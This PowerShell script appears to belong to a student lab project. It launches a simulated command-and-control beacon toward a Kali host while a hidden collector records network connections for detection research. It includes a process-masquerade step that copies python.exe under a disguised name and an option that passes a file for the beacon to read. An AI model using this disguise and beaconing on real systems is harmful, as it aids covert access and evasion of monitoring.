# run-sample.ps1 —— 启动一次样本采集（20241422 穆弈涵）
# 作用：按 samples/configs/S*.ini 启动 beacon，同时用 collect-netstat.ps1 采集连接快照。
# 用法：
#   .\scripts\run-sample.ps1 -Sample S1 -Run r01 -KaliHost 192.168.110.130
#   .\scripts\run-sample.ps1 -Sample S1 -Run test -KaliHost 127.0.0.1 -OverrideInterval 3 -OverrideCount 5
# 产出：data/raw/<Sample>/run<Run>/ 下 conn.csv、beacon.log、run.txt

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)][string]$Sample,
    [string]$Run = "r01",
    [string]$KaliHost = "127.0.0.1",
    [double]$OverrideInterval = 0,
    [int]$OverrideCount = 0,
    [int]$OverridePort = 0,
    [int]$PollSec = 2,
    [double]$Hold = 1.5,
    [switch]$NoCollector
)

$ErrorActionPreference = "Stop"
$root = Split-Path -Parent $PSScriptRoot
$iniPath = Join-Path $root "samples\configs\$Sample.ini"
if (-not (Test-Path $iniPath)) { throw "config not found: $iniPath" }

$cfg = @{}
foreach ($line in Get-Content $iniPath -Encoding UTF8) {
    $t = $line.Trim()
    if ($t -eq "" -or $t.StartsWith("#") -or $t.StartsWith("[")) { continue }
    $i = $t.IndexOf("=")
    if ($i -lt 1) { continue }
    $cfg[$t.Substring(0, $i).Trim()] = $t.Substring($i + 1).Trim()
}

$interval = if ($OverrideInterval -gt 0) { $OverrideInterval } else { [double]$cfg["interval"] }
$count    = if ($OverrideCount -gt 0)    { $OverrideCount }    else { [int]$cfg["count"] }
$port     = if ($OverridePort -gt 0) { $OverridePort } else { [int]$cfg["port"] }
$jitter   = if ($cfg.ContainsKey("jitter")) { [double]$cfg["jitter"] } else { 0 }
$mask     = $cfg["masquerade"]

$outDir = Join-Path $root "data\raw\$Sample\run$Run"
New-Item -ItemType Directory -Force -Path $outDir | Out-Null
$csv = Join-Path $outDir "conn.csv"
$blog = Join-Path $outDir "beacon.log"

$collector = Join-Path $PSScriptRoot "collect-netstat.ps1"
$beaconPy  = Join-Path $PSScriptRoot "beacon.py"
$durationMin = [math]::Ceiling(($interval * ($count - 1) / 60.0) + 1.5)

Write-Host ("[1/3] sample={0} run={1} target={2}:{3} interval={4}s count={5} duration={6}min" -f `
    $Sample, $Run, $KaliHost, $port, $interval, $count, $durationMin)

$collectorProc = $null
if (-not $NoCollector) {
    $collectorProc = Start-Process -FilePath "powershell.exe" -ArgumentList @(
        "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $collector,
        "-OutFile", $csv, "-IntervalSec", "$PollSec", "-DurationMin", "$durationMin", "-Tag", "$Sample-$Run"
    ) -PassThru -WindowStyle Hidden
    Write-Host ("[2/3] collector pid={0} -> {1}" -f $collectorProc.Id, $csv)
    Start-Sleep -Seconds 3   # 预热：等采集器拍下第一张快照再开始发心跳
} else {
    Write-Host "[2/3] collector skipped (NoCollector)"
}

$pyExe = Join-Path $env:LOCALAPPDATA "Programs\Python\Python312\python.exe"
if (-not (Test-Path $pyExe)) {
    $pyCmd = Get-Command py -ErrorAction SilentlyContinue
    if ($pyCmd) { $pyExe = $pyCmd.Source }
}
if (-not $pyExe -or -not (Test-Path $pyExe)) { throw "python not found" }

$useExe = $pyExe
$envBackup = $env:PYTHONHOME
if ($mask) {
    $maskDir = Join-Path $env:TEMP ("mask-" + $Sample + "-" + $Run)
    New-Item -ItemType Directory -Force -Path $maskDir | Out-Null
    $pyHome = Split-Path -Parent $pyExe
    Copy-Item $pyExe (Join-Path $maskDir $mask) -Force
    foreach ($dll in @("python312.dll", "python3.dll")) {
        $src = Join-Path $pyHome $dll
        if (Test-Path $src) { Copy-Item $src $maskDir -Force }
    }
    $useExe = Join-Path $maskDir $mask
    $env:PYTHONHOME = $pyHome
    Write-Host ("[2/3] masquerade: {0} (PYTHONHOME={1})" -f $useExe, $pyHome)
}

Write-Host "[3/3] beacon start"
$beaconArgs = @($beaconPy, "--host", $KaliHost, "--port", "$port", "--interval", "$interval",
                "--jitter", "$jitter", "--count", "$count", "--tag", $Sample, "--out", $blog, "--hold", "$Hold")
if ($cfg.ContainsKey("read_file") -and $cfg["read_file"]) { $beaconArgs += @("--read-file", $cfg["read_file"]) }
& $useExe @beaconArgs

if ($collectorProc -and -not $collectorProc.HasExited) {
    Start-Sleep -Seconds 3
    Stop-Process -Id $collectorProc.Id -Force -ErrorAction SilentlyContinue
}

if ($envBackup) { $env:PYTHONHOME = $envBackup } else { Remove-Item Env:\PYTHONHOME -ErrorAction SilentlyContinue }

$summary = @(
    "sample=$Sample",
    "run=$Run",
    "target=$KaliHost`:$port",
    "interval=$interval",
    "jitter=$jitter",
    "count=$count",
    "masquerade=$mask",
    "student=20241422",
    "started=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')",
    "outdir=$outDir"
) -join "`n"
[IO.File]::WriteAllText((Join-Path $outDir "run.txt"), $summary, (New-Object System.Text.UTF8Encoding($false)))

Write-Host ("done: {0}" -f $outDir)
Get-ChildItem $outDir | Select-Object Name, @{n = "KB"; e = { [math]::Round($_.Length / 1KB, 1) } } | Format-Table -AutoSize
